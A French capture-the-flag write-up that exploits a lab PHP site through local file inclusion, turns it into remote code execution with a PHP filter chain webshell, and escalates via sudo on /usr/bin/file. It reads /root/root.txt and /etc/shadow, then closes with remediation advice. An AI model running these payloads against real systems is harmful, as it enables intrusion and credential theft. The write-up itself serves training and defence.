# Marvel vs DC

- **Catégorie :** Injection
- **Difficulté :** medium
- **Cible :** `10.10.0.39:80` (`superheroes`)
- **Objectif :** récupérer le `user.txt` **puis** le `root.txt`
- **Flags :** `EPI{...}` (user) + `EPI{...}` (root)

---

## Résumé de la chaîne d'exploitation

```
Recon HTML de la page d'accueil (?view=dc / ?view=marvel)
  └─> Pattern d'inclusion PHP dynamique (include $_GET['view'] . $ext)
        └─> LFI confirmée via ?view=dc/../../../../etc/passwd&extension=
              └─> Lecture du code source (php://filter/convert.base64-encode)
                    └─> Filtre naïf strpos('dc' | 'marvel') contourné par path traversal
                          └─> LFI → RCE via PHP Filter Chain (Synacktiv)
                                └─> Énumération en tant que www-data
                                      └─> user.txt : chmod 644 sur unguessable_user_dot_txt_file.txt (owner www-data, mode 000)
                                            └─> Flag USER 🏁
                                                  └─> sudo -l : (root) NOPASSWD /usr/bin/file
                                                        └─> Abus GTFOBins : `file -f /root/root.txt` fuit le contenu via stderr
                                                              └─> Flag ROOT 🏁
```

---

## Techniques utilisées

- Reconnaissance manuelle du HTML pour repérer un paramètre GET suspicieux (`?view=`)
- Local File Inclusion (LFI) avec traversée de répertoires + neutralisation du suffixe `.php` via un second paramètre
- Contournement d'un filtre `strpos` naïf en glissant la sous-chaîne autorisée dans le path traversal
- Lecture de code source distant via le wrapper `php://filter/convert.base64-encode`
- Discrimination d'existence de fichiers via la taille de la réponse HTTP (oracle aveugle)
- Escalade LFI → RCE via **PHP Filter Chain Oracle** (Synacktiv)
- Abus des permissions Linux : `chmod` autorisé au **owner** indépendamment du mode courant du fichier
- **Énumération priv-esc post-RCE** (`sudo -l`, SUID, capabilities, cron, ports, container Docker)
- **GTFOBins** : abus d'un binaire NOPASSWD (`/usr/bin/file`) pour lire des fichiers arbitraires en root via son option `-f`

## Outils utilisés

`curl`, `bash`, `perl` (extraction multiline), `python3`, `git`,
[`php_filter_chain_generator`](https://github.com/synacktiv/php_filter_chain_generator) (Synacktiv),
[GTFOBins](https://gtfobins.github.io/gtfobins/file/) pour le vecteur d'escalade

---

## 1. Reconnaissance — analyse de la page d'accueil

```bash
curl -s "http://10.10.0.39/" | grep -oE '(src|href)="[^"]*"'
```

```
href="/style.css"
href="/?view=dc"
href="/?view=marvel"
```

**Analyse :** deux liens utilisent un paramètre `view=`. C'est un pattern classique d'inclusion PHP dynamique du type `include($_GET['view'] . '.php')` — indicateur fort de LFI (Local File Inclusion).

Les fichiers `dc.php` et `marvel.php` existent bien (retour 200) mais leur contenu est purement décoratif (image aléatoire) — ce ne sont pas la vraie cible, juste ce que l'appli est censée servir "normalement".

> **🔎 Réflexe débutant :** dès qu'un paramètre GET porte un nom qui ressemble à un fichier (`view`, `page`, `file`, `template`, `lang`, `include`), tester la LFI. Les développeurs qui écrivent `include($_GET[...])` sont plus nombreux qu'on ne le croit.

---

## 2. Confirmation de la LFI

Test avec traversée de répertoires vers `/etc/passwd`, en gardant `dc` dans la valeur (au cas où un filtre le vérifie) et en neutralisant le suffixe `.php` grâce à un paramètre `extension=` vide :

```bash
curl -s "http://10.10.0.39/?view=dc/../../../../etc/passwd&extension="
```

```
Here you go!root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
...
```

**LFI confirmée.** Aucun utilisateur non-système n'apparaît dans `/etc/passwd` → c'est probablement un container Docker (confirmé plus tard via `/proc/mounts`).

> **🔎 Pourquoi `dc/../../../../etc/passwd` ?**
> - `dc/` fait passer un éventuel filtre qui cherche la sous-chaîne `"dc"`.
> - `../../../../` remonte l'arborescence pour atteindre la racine (on met plusieurs `../` par sécurité — un `../` en trop ne casse rien, le système simplifie).
> - `etc/passwd` est le fichier standard pour prouver une LFI (toujours lisible, jamais sensible).
>
> **🔎 Pourquoi `&extension=` (vide) ?**
> On verra en §3 que le code fait `include $_GET['view'] . $_GET['extension']`. Si on ne met pas `extension`, le code met `.php` par défaut → l'include cherche `/etc/passwd.php` qui n'existe pas. En envoyant `extension=` vide, on annule ce suffixe.

---

## 3. Lecture du code source de l'application

On utilise le wrapper `php://filter` pour récupérer le code PHP en base64 sans qu'il ne soit exécuté (sinon PHP exécute le fichier au lieu de le renvoyer) :

```bash
curl -s "http://10.10.0.39/?view=php://filter/convert.base64-encode/resource=dc/../../../../var/www/html/index.php&extension=" \
  | grep -oE '[A-Za-z0-9+/=]{40,}' | base64 -d
```

Extrait pertinent du `index.php` récupéré :

```php
$ext = isset($_GET["extension"]) ? $_GET["extension"] : '.php';
if(isset($_GET['view'])) {
    if(containsStr($_GET['view'], 'dc') || containsStr($_GET['view'], 'marvel')) {
        echo 'Here you go!';
        include $_GET['view'] . $ext;
    }
}
```

**Analyse du filtre :**

- `containsStr` utilise `strpos` — il vérifie juste la présence de la sous-chaîne `"dc"` ou `"marvel"` **n'importe où** dans `$_GET['view']`.
- Notre payload `dc/../../../../etc/passwd` passe trivialement (le mot `dc` est bien présent au début).
- Le paramètre `extension=` vide supprime le suffixe `.php` par défaut, permettant d'inclure des fichiers sans extension.

> **🔎 Le wrapper `php://filter`** est un flux PHP qui applique des transformations à la volée. `convert.base64-encode` encode le contenu du fichier en base64 avant de le renvoyer. Sans ça, PHP exécuterait `index.php` (on ne verrait que la page HTML rendue, pas le code). L'encodage base64 garantit aussi que le contenu ne contient plus de `<?php` — donc l'include ne l'interprète pas.

---

## 4. Discrimination d'existence via la taille de réponse

L'include échoue **silencieusement** quand le fichier n'existe pas ou n'est pas lisible. Pour tester des chemins en aveugle, on utilise la taille du body HTTP comme oracle :

```bash
curl -s -o /dev/null -w "SIZE:%{size_download}\n" \
  "http://10.10.0.39/?view=dc/../../../../etc/passwd&extension="
# → SIZE:1317   (contenu inclus)

curl -s -o /dev/null -w "SIZE:%{size_download}\n" \
  "http://10.10.0.39/?view=dc/../../../../etc/fichier_bidon&extension="
# → SIZE:478    (baseline HTML uniquement)
```

**Baseline = 478 → miss. Toute réponse `> 478` = HIT (fichier lisible par `www-data`).**

Ce baseline sert à fuzzer aveuglément l'existence du `user.txt`. Malheureusement aucun chemin standard (`/user.txt`, `/root/user.txt`, `/var/www/html/user.txt`, `/home/*/user.txt`, `/app/user.txt`, `/flag.txt`…) ne retourne un HIT.

**→ Le fichier a un nom non-standard ou dans un chemin non-standard.** Il faut lister le filesystem, donc obtenir une **RCE**.

> **🔎 Options `curl` utiles ici :**
> - `-s` : silencieux (pas de barre de progression)
> - `-o /dev/null` : jette le body (on ne veut que la taille)
> - `-w "SIZE:%{size_download}\n"` : affiche la taille du body téléchargé

---

## 5. Escalade LFI → RCE via PHP Filter Chain

**Techniques essayées avant d'arriver à la bonne** (documenter les fausses pistes fait partie de l'apprentissage) :

- ❌ `data://text/plain;base64,…` — bloqué (`allow_url_include=Off`)
- ❌ `pearcmd.php` — absent (`SIZE:478` sur `/usr/share/php/pearcmd.php`)
- ❌ Session poisoning — l'app n'appelle jamais `session_start()`
- ❌ Log poisoning — logs Apache non lisibles par `www-data`
- ✅ **PHP Filter Chain Oracle** — fonctionne avec `include()` + `php://filter`, sans besoin d'`allow_url_include`

> **🔎 PHP Filter Chain Oracle** (Synacktiv, 2022) : une longue chaîne de conversions `iconv` + `base64` appliquée à un flux vide (`php://temp`) permet de **synthétiser du code PHP arbitraire**. Certaines conversions produisent des octets contrôlés selon leur position, et en empilant les filtres on peut assembler un payload byte par byte. Le générateur automatise ça.

### 5.1 Installation du générateur

```bash
git clone https://github.com/synacktiv/php_filter_chain_generator.git /tmp/php_filter_chain_generator
```

> **⚠️ Si `git clone` échoue avec `Could not resolve host` :** DNS cassé (souvent quand la VPN du challenge écrase `/etc/resolv.conf`). Correctif :
> ```bash
> echo "nameserver 1.1.1.1" | sudo tee /etc/resolv.conf
> ```

### 5.2 Génération et adaptation de la chaîne

```bash
# Génération d'une chaîne qui produit <?=system($_GET[0]);?>
CHAIN=$(python3 /tmp/php_filter_chain_generator/php_filter_chain_generator.py \
  --chain '<?=system($_GET[0]);?>' 2>&1 | grep -oE 'php://filter[^ ]*')
```

**Adaptation au filtre "dc" :** la chaîne générée se termine par `resource=php://temp`, qui ne contient pas la sous-chaîne "dc". On remplace donc par un fichier valide contenant "dc" dans son path — `/var/www/html/dc.php` (existe, lisible, petit) :

```bash
CHAIN_DC="${CHAIN/resource=php:\/\/temp/resource=\/var\/www\/html\/dc.php}"
```

### 5.3 Exécution d'une commande

```bash
curl -s -G "http://10.10.0.39/" \
  --data-urlencode "view=${CHAIN_DC}" \
  --data-urlencode "extension=" \
  --data-urlencode "0=id"
```

```
Here you go!uid=33(www-data) gid=33(www-data) groups=33(www-data),4(adm)
```

🎉 **RCE obtenue en tant que `www-data`.**

> **🔎 `curl -G` + `--data-urlencode`** : cette combinaison encode correctement les valeurs (`?` `=` `+` `/`…) et les colle en query string GET. Absolument nécessaire ici, sinon la chaîne (qui contient plein de caractères spéciaux) est cassée par le shell.

### 5.4 Helper réutilisable

Pour ne pas retaper la chaîne à chaque commande, on fabrique un petit helper :

```bash
cat > /tmp/run.sh << 'BASH_EOF'
#!/bin/bash
TARGET="http://10.10.0.39"
CHAIN=$(python3 /tmp/php_filter_chain_generator/php_filter_chain_generator.py \
  --chain '<?=system($_GET[0]);?>' 2>&1 | grep -oE 'php://filter[^ ]*')
CHAIN_DC="${CHAIN/resource=php:\/\/temp/resource=\/var\/www\/html\/dc.php}"
curl -s -G "$TARGET/" \
  --data-urlencode "view=${CHAIN_DC}" \
  --data-urlencode "extension=" \
  --data-urlencode "0=$1" \
| perl -0777 -ne 'if(/Here you go!(.*?)<\/div>/s){print $1}' \
| tr -cd '[:print:]\n\t'
echo
BASH_EOF
chmod +x /tmp/run.sh
```

À partir de maintenant : `bash /tmp/run.sh "<commande>"` exécute n'importe quoi côté serveur.

> **🔎 Les 2 filtres en bout de pipe** (`perl` + `tr`) servent à nettoyer la sortie :
> - `perl -0777 -ne '...'` extrait ce qui est entre `Here you go!` et `</div>` (donc uniquement le retour de la commande, pas le HTML autour).
> - `tr -cd '[:print:]\n\t'` supprime les octets non-imprimables — le PHP Filter Chain laisse traîner du binaire résiduel après l'exécution.

---

## 6. Énumération du filesystem — user.txt

**Listing du webroot :**

```bash
bash /tmp/run.sh "ls -la /var/www/html/"
```

```
total 60
drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 .
drwxr-xr-x 1 root     root     4096 Aug 27 11:43 ..
drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 dc
-rw-r--r-- 1 www-data www-data   48 Jul 23 13:42 dc.php
drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 fonts
-rw-r--r-- 1 www-data www-data 1027 Jul 23 13:42 index.php
drwxr-xr-x 1 www-data www-data 4096 Jul 23 13:42 marvel
-rw-r--r-- 1 www-data www-data   52 Jul 23 13:42 marvel.php
-rw-r--r-- 1 www-data www-data 1461 Jul 23 13:42 style.css
---------- 1 www-data www-data   52 Jul 23 13:42 unguessable_user_dot_txt_file.txt
```

**Analyse :**

- Le fichier cible s'appelle **`unguessable_user_dot_txt_file.txt`** — nom délibérément choisi pour être introuvable par fuzzing sur wordlists standards (SecLists & co).
- Ses permissions sont `----------` (mode **000**) : aucune permission de lecture pour personne, y compris le propriétaire `www-data`.
- **Mais** : sous Linux, l'appel système `chmod()` est autorisé pour le **propriétaire** du fichier (ou root), **indépendamment du mode courant**. Comme on est `www-data` et que le fichier appartient à `www-data`, on peut le rendre lisible.

> **🔎 Piège classique :** un mode `000` (`----------`) donne une fausse impression de sécurité. Le propriétaire garde toujours le droit de faire `chmod()` — c'est un attribut fondamental de l'inode, indépendant des bits `rwx`.

---

## 7. Récupération du flag USER

```bash
bash /tmp/run.sh "chmod 644 /var/www/html/unguessable_user_dot_txt_file.txt && cat /var/www/html/unguessable_user_dot_txt_file.txt"
```

```
EPI{...}
```

🏁 **Flag USER validé.**

---

## 8. Énumération pour l'escalade de privilèges

Maintenant qu'on a une RCE stable en `www-data`, on cherche à passer root. On procède du vecteur le plus rentable au moins rentable.

### 8.1 Sudo (le vecteur roi)

```bash
bash /tmp/run.sh "sudo -n -l 2>&1"
```

```
Matching Defaults entries for www-data on superheroes:
    env_reset, mail_badpass, secure_path=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin, use_pty

User www-data may run the following commands on superheroes:
    (root) NOPASSWD: /usr/bin/file
```

🎯 **Vecteur trouvé** : `www-data` peut exécuter `/usr/bin/file` en root, sans mot de passe.

> **🔎 Options `sudo` :**
> - `sudo -n` : **non-interactive**. Requis parce qu'on est via RCE web (pas de TTY). Si sudo veut un password, il refuse au lieu de bloquer.
> - `sudo -l` : liste les commandes que l'utilisateur peut lancer en sudo. La sortie révèle ici que `NOPASSWD: /usr/bin/file` — c'est un cadeau.

### 8.2 Vecteurs testés en parallèle (fausses pistes documentées)

Ces vérifications sont un réflexe systématique, à faire même si `sudo -l` a déjà donné une piste (parfois plusieurs vecteurs, on prend le plus simple).

**Cron / timers root :**

```bash
bash /tmp/run.sh "cat /etc/crontab 2>&1; ls -la /etc/cron.d/ /etc/cron.daily/ 2>&1"
```

→ Pas de crontab, seulement des jobs par défaut (`apache2`, `apt-compat`, `dpkg`). Rien d'exploitable.

**Fichiers appartenant à root et writable par `www-data` :**

```bash
bash /tmp/run.sh "find / -writable -uid 0 -type f 2>/dev/null | grep -vE '^/(proc|sys)' | head -30"
```

→ Vide.

**Binaires SUID / capabilities :**

```bash
bash /tmp/run.sh "find / -perm -4000 -type f 2>/dev/null; getcap -r / 2>/dev/null"
```

→ Uniquement les SUID Debian par défaut (`mount`, `passwd`, `su`, `sudo`, …). Rien de custom. Aucune capability.

**Container Docker ? Docker socket exposé ?**

```bash
bash /tmp/run.sh "ls -la /var/run/docker.sock /run/docker.sock 2>&1; cat /proc/1/cgroup"
```

→ Pas de socket Docker (donc pas de container escape trivial). Confirmé qu'on est bien dans un container Debian isolé (`0::/`).

**Processus qui tournent en root :**

```bash
bash /tmp/run.sh "ps -ef 2>&1 | head -40"
```

→ Bash init (`/root/scripts/init.sh`), Apache, ses workers. Rien d'exploitable directement (pas de service tiers en root sur un port abusable).

**Bilan :** un seul vrai vecteur → **`sudo -n /usr/bin/file`**.

---

## 9. Exploitation GTFOBins : `file -f` pour lire un fichier arbitraire

`file` n'a **pas** de shell escape direct (contrairement à `less`, `vim`, `find -exec`…). Mais il expose une option `-f LISTFILE` qui lit une **liste de chemins ligne par ligne** depuis `LISTFILE`, puis tente d'identifier chacun. Si un chemin listé n'existe pas, `file` affiche un message d'erreur **contenant le chemin verbatim** :

```
<contenu de la ligne>: cannot open `<contenu de la ligne>' (No such file or directory)
```

En passant à `file -f` un fichier privilégié comme `/root/root.txt`, il va être lu **en root** (grâce à `sudo`), et chacune de ses lignes va apparaître dans la sortie d'erreur → **lecture arbitraire**.

> **🔎 Référence** : c'est le pattern documenté sur [GTFOBins — file / File Read](https://gtfobins.github.io/gtfobins/file/#file-read).
> GTFOBins recense des binaires Unix légitimes qui, mal configurés (SUID, sudo NOPASSWD, capabilities), permettent lecture, écriture, ou exécution privilégiée.

### 9.1 Lecture du root.txt

```bash
bash /tmp/run.sh "sudo -n /usr/bin/file -f /root/root.txt 2>&1"
```

```
EPI{...}: cannot open `EPI{...}' (No such file or directory)
```

Le contenu du flag apparaît directement dans le message d'erreur.

> **🔎 Pourquoi `2>&1` est indispensable :** `file -f` écrit les erreurs "cannot open" sur **stderr**. Le RCE via `system()` ne capture que **stdout**. Sans redirection, la sortie est vide. C'est un piège fréquent : quand une commande "ne rend rien" via RCE, toujours essayer `2>&1`.

### 9.2 Bonus — hash root

Le même vecteur permet de lire n'importe quel fichier. Récupérer `/etc/shadow` donne le hash root, crackable offline avec `john` ou `hashcat` :

```bash
bash /tmp/run.sh "sudo -n /usr/bin/file -f /etc/shadow 2>&1"
```

```
root:$6$...$...:20051:0:99999:7:::: cannot open `root:$6$...$...:20051:0:99999:7::::' (...)
...
```

---

## 10. Récupération du flag ROOT

```
EPI{...}
```

🏁 **Challenge validé.**

---

## Remédiations (bonnes pratiques défensives)

### Côté application PHP (§1 à §7)

- **Ne jamais faire `include($_GET[...])`** — même avec un filtre. Utiliser une **whitelist stricte** : `switch($_GET['view']) { case 'dc': include 'dc.php'; break; case 'marvel': include 'marvel.php'; break; default: http_response_code(400); }`. Un `strpos` naïf laisse passer tout chemin contenant la sous-chaîne.
- **Ne pas concaténer un suffixe utilisateur** au chemin d'include (`$view . $_GET['extension']`) : ça permet trivialement de neutraliser le suffixe.
- **Restreindre les stream wrappers** dans les includes via `disable_functions` + `open_basedir`. Bannir `php://filter`, `data://`, `expect://`, `phar://`. En production PHP 8+, la directive `allow_url_include=Off` est indispensable (elle est déjà off ici, mais ça n'a pas suffi contre les filter chains).
- **Baseline HTTP constante** : renvoyer la même taille/headers quel que soit le résultat de l'include, pour empêcher les oracles de taille (§4).
- **Propriétaire des fichiers sensibles ≠ utilisateur web** : le `user.txt` ne doit **jamais** appartenir à `www-data`. Un mode `000` donne une fausse sécurité : le propriétaire peut toujours `chmod`. Le secret doit appartenir à un autre utilisateur (ex. `root`) et être exposé via un mécanisme contrôlé (endpoint authentifié, SUID audité…).

### Côté configuration système (§8 à §10)

- **Aucun binaire à parseur en NOPASSWD** : `file`, `less`, `more`, `strings`, `awk`, `sed`, `vim`, `find`, `xxd`, `perl`, `python`, `ruby`… la plupart ont un mode qui lit un fichier arbitraire — ils cassent trivialement la barrière lecture privilégiée, même sans "shell escape" apparent. **Toujours consulter [GTFOBins](https://gtfobins.github.io/)** avant d'ajouter une règle `sudo`.
- **Principe de moindre privilège** : `www-data` ne devrait avoir **aucune** entrée dans `/etc/sudoers.d/`. Si un besoin fonctionnel existe (redémarrer un service, purger un cache), écrire un script wrapper minimaliste avec arguments vérifiés, et donner sudo sur ce wrapper — pas sur un binaire système.
- **Isoler le compte web** : dans un container, faire tourner Apache/PHP en tant qu'utilisateur non-privilégié dédié qui ne possède ni le webroot ni les fichiers de flag. Si l'attaquant obtient une RCE web, il tombe sur un compte avec un rayon d'action minimal.
- **Auditer `/etc/sudoers.d/`** régulièrement : les règles y sont souvent ajoutées "juste pour tester" et oubliées.

---
